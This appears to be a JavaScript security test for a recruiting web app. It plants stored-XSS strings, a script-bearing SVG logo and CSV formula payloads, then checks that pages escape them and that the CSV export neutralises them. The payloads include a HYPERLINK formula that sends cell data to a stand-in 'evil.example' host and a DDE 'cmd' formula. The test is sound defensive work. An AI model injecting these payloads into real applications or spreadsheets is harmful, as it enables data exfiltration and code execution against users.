// Attack list item 6: stored XSS (candidate name, job title, answers, notes, agency name, integrity detail,
// logo upload) and CSV formula injection on the export.
//   node tests/security/04-injection.mjs      (server on :3312). Restores the agency settings it changes.
import { callAction, check, db, ensureContact, finish, raw, saveNoteForm, sessionCookie, startInterview, submitForm } from "./lib/http.mjs";

const cookie = await sessionCookie();
await ensureContact(cookie);
const J = { "Content-Type": "application/json" };
const post = (p, c, body) => raw(p, { method: "POST", headers: { ...J, Cookie: c }, body: JSON.stringify(body) });
const XSS = ["<svg/onload=alert(1)>", '"><script>alert(2)</script>', "</script><script>alert(3)</script>", "<img src=x onerror=alert(4)>"];
const CSV = ['=HYPERLINK("http://evil.example/?"&A1,"click")', "+1+1", "-2+3", "@SUM(1+1)", "\t=1+1", "\r=1+1", "=cmd|' /C calc'!A0"];
const c = await db();
const origSettings = (await c.execute("select agency_name, accent_color, retention_days from settings where id=1")).rows[0];

// ---- job (title/description reach candidates, the model prompt and the CSV) ------
const jobRes = await submitForm("/dashboard/jobs/new", cookie, {
  title: XSS[0] + " Engineer",
  description: "We need an engineer who builds reliable services, reviews code carefully and works with product teams on delivery. " + XSS[1],
  seniority: "Mid-level", lengthMinutes: "15", language: "en-US",
});
const jobId = /\/dashboard\/jobs\/([^/?#]+)/.exec(jobRes.location ?? "")[1];
const guide = JSON.parse((await c.execute({ sql: "select guide from jobs where id=?", args: [jobId] })).rows[0].guide);
await callAction("saveGuide", [jobId, guide, true], { cookie });

// ---- candidates with hostile names, answers, notes -------------------------------
const hostile = [...XSS.map((x) => ({ name: x, answer: "I answered with " + x })), ...CSV.map((x) => ({ name: x, answer: "plain answer with enough words to be a real answer here" }))];
const ids = [];
for (const [i, h] of hostile.entries()) {
  const inv = await callAction("createInviteAction", [jobId, { name: h.name, email: `h${i}@example.com`, allowText: true }], { cookie });
  const token = /\/i\/([A-Za-z0-9_-]{20,})/.exec(inv.text)?.[1];
  if (!token) { console.log("  (invite refused for", JSON.stringify(h.name), ")"); continue; }
  const S = await startInterview(token);
  await post("/api/interview/turn", S.cookie, { kind: "continue" });
  await post("/api/interview/turn", S.cookie, { kind: "answer", text: h.answer, source: "text" });
  await post("/api/interview/events", S.cookie, { type: ["paste", "typed_text", "shortcut", "copy", "tab_hidden", "window_blur", "extra_display", "camera_off"][i % 8], detail: XSS[i % XSS.length] }); // wave 7: all signal types
  await post("/api/interview/end", S.cookie, {});
  const id = S.cookie.split("=")[1].split(".")[0];
  ids.push(id);
  await saveNoteForm(cookie, id, CSV[i % CSV.length] + " " + XSS[i % XSS.length]).catch(() => null);
}
await new Promise((r) => setTimeout(r, 1500)); // reports are generated after the response

// ---- agency settings / logo --------------------------------------------------------
const evilAgency = XSS[3] + "</title>";
const svg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(1)</script></svg>';
const asPng = new File([svg], "logo.png", { type: "image/png" });
const asSvg = new File([svg], "logo.svg", { type: "image/svg+xml" });
const big = new File([Buffer.alloc(301 * 1024, 1)], "big.png", { type: "image/png" });
const settingsForm = (extra) => submitForm("/dashboard/settings", cookie, { agencyName: evilAgency.slice(0, 80), accentColor: "#2f5bea", retentionDays: "30", privacyContact: "privacy@appsec.example", ...extra });
const s1 = await settingsForm({ logo: asSvg });
check("X1", "an SVG upload (image/svg+xml) is refused", /PNG, JPEG or WebP/.test(s1.text) || !((await c.execute("select logo from settings")).rows[0].logo ?? "").startsWith("data:image/svg"));
const s2 = await settingsForm({ logo: big });
check("X2", "an oversized logo (>300 KB) is refused", /300 KB/.test(s2.text) || (await c.execute("select length(logo) n from settings")).rows[0].n === null);
await settingsForm({ logo: asPng });
const stored = (await c.execute("select logo from settings")).rows[0].logo ?? "";
const decoded = Buffer.from(stored.split(",")[1] ?? "", "base64").toString("utf8");
check("X3", "logo bytes are validated against the claimed image type (script/SVG bytes labelled image/png are refused)", !decoded.includes("<script"),
  `stored ${stored.slice(0, 22)}… decoding to "${decoded.slice(0, 30)}…"; rendered only via <img src=data:image/png>, so not script-executing today (defence in depth only)`);

// control: a real PNG must be accepted, otherwise X1-X3 could be passing only because the settings post itself failed
const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64");
await settingsForm({ logo: new File([PNG], "ok.png", { type: "image/png" }) });
const ok = (await c.execute("select logo from settings")).rows[0].logo ?? "";
check("X3c", "control: a genuine PNG logo is accepted and stored (so X1-X3 are not vacuous)", ok.startsWith("data:image/png;base64,iVBOR"), ok.slice(0, 30));

// ---- stored XSS: render every recruiter page and look for raw markup ---------------
const pages = [`/dashboard`, `/dashboard/jobs/${jobId}`, `/dashboard/jobs/${jobId}/compare`, `/dashboard/settings`, `/dashboard/audit`, ...ids.map((id) => `/dashboard/candidates/${id}`)];
const rawHits = [];
for (const p of pages) {
  const r = await raw(p, { headers: { Cookie: cookie } });
  for (const x of [...XSS, evilAgency]) if (r.text.includes(x)) rawHits.push(`${p} contains unescaped ${JSON.stringify(x)}`);
  if (/<script>alert\(\d\)/.test(r.text) || /<svg\/onload/.test(r.text) || /<img src=x onerror/.test(r.text)) rawHits.push(`${p} has live markup`);
}
const storedNotes = (await c.execute({ sql: `select count(*) n from candidates where id in (${ids.map(() => "?").join(",")}) and note like '%<%'`, args: ids })).rows[0].n;
check("X3b", "precondition: the hostile reviewer notes were really stored (a note helper that silently saves nothing would make X4 and X6 vacuous for notes)", Number(storedNotes) === ids.length, `${storedNotes} of ${ids.length} candidates have a stored note containing markup`);
check("X4", `hostile names, job title/description, answers, notes, agency name and event detail render escaped on ${pages.length} recruiter pages (${ids.length} candidates)`, rawHits.length === 0 && ids.length > 0, rawHits.slice(0, 4).join("; "));

const link = (await callAction("createInviteAction", [jobId, { name: XSS[0], email: "x@example.com", allowText: true }], { cookie })).text;
const t = /\/i\/([A-Za-z0-9_-]{20,})/.exec(link)?.[1];
const candPage = await raw(`/i/${t}`);
check("X5", "candidate lobby renders the hostile first name, job title and agency name escaped", Boolean(t) && !candPage.text.includes("<svg/onload") && !candPage.text.includes("<img src=x onerror") && candPage.text.includes("&lt;svg/onload=alert(1)&gt;") && !/<title>[^<]*<svg/.test(candPage.text));

// ---- CSV formula injection ----------------------------------------------------------
const exp = await raw(`/api/jobs/${jobId}/export`, { headers: { Cookie: cookie } });
function parseCsv(text) {
  const rows = []; let row = [], cell = "", q = false;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (q) { if (ch === '"' && text[i + 1] === '"') { cell += '"'; i++; } else if (ch === '"') q = false; else cell += ch; }
    else if (ch === '"') q = true;
    else if (ch === ",") { row.push(cell); cell = ""; }
    else if (ch === "\n") { row.push(cell.replace(/\r$/, "")); rows.push(row); row = []; cell = ""; }
    else cell += ch;
  }
  return rows;
}
const cells = parseCsv(exp.text.replace(/^﻿/, "")).flat();
const evil = cells.filter((x) => /^[=+\-@\t\r]/.test(x) && !/^-?\d+(\.\d+)?$/.test(x));
check("X6", `CSV export: no cell starts with = + - @ TAB or CR (checked ${cells.length} cells incl. ${CSV.length} formula payloads in names and notes)`, evil.length === 0, evil.slice(0, 3).join(" | "));
check("X6b", "control: the export actually contains the hostile rows (test is not vacuous)", exp.text.includes("HYPERLINK") && exp.text.includes("SUM(1+1)"), `export ${exp.status}, ${exp.text.length} bytes`);
check("X6c", "CSV response is a download with nosniff and a sanitised filename", /attachment; filename="[a-z0-9_-]+-candidates\.csv"/.test(exp.headers.get("content-disposition") ?? "") && exp.headers.get("x-content-type-options") === "nosniff", exp.headers.get("content-disposition"));

await c.execute({ sql: "update settings set agency_name=?, accent_color=?, retention_days=?, logo=null where id=1", args: [origSettings.agency_name, origSettings.accent_color, origSettings.retention_days] });
finish();
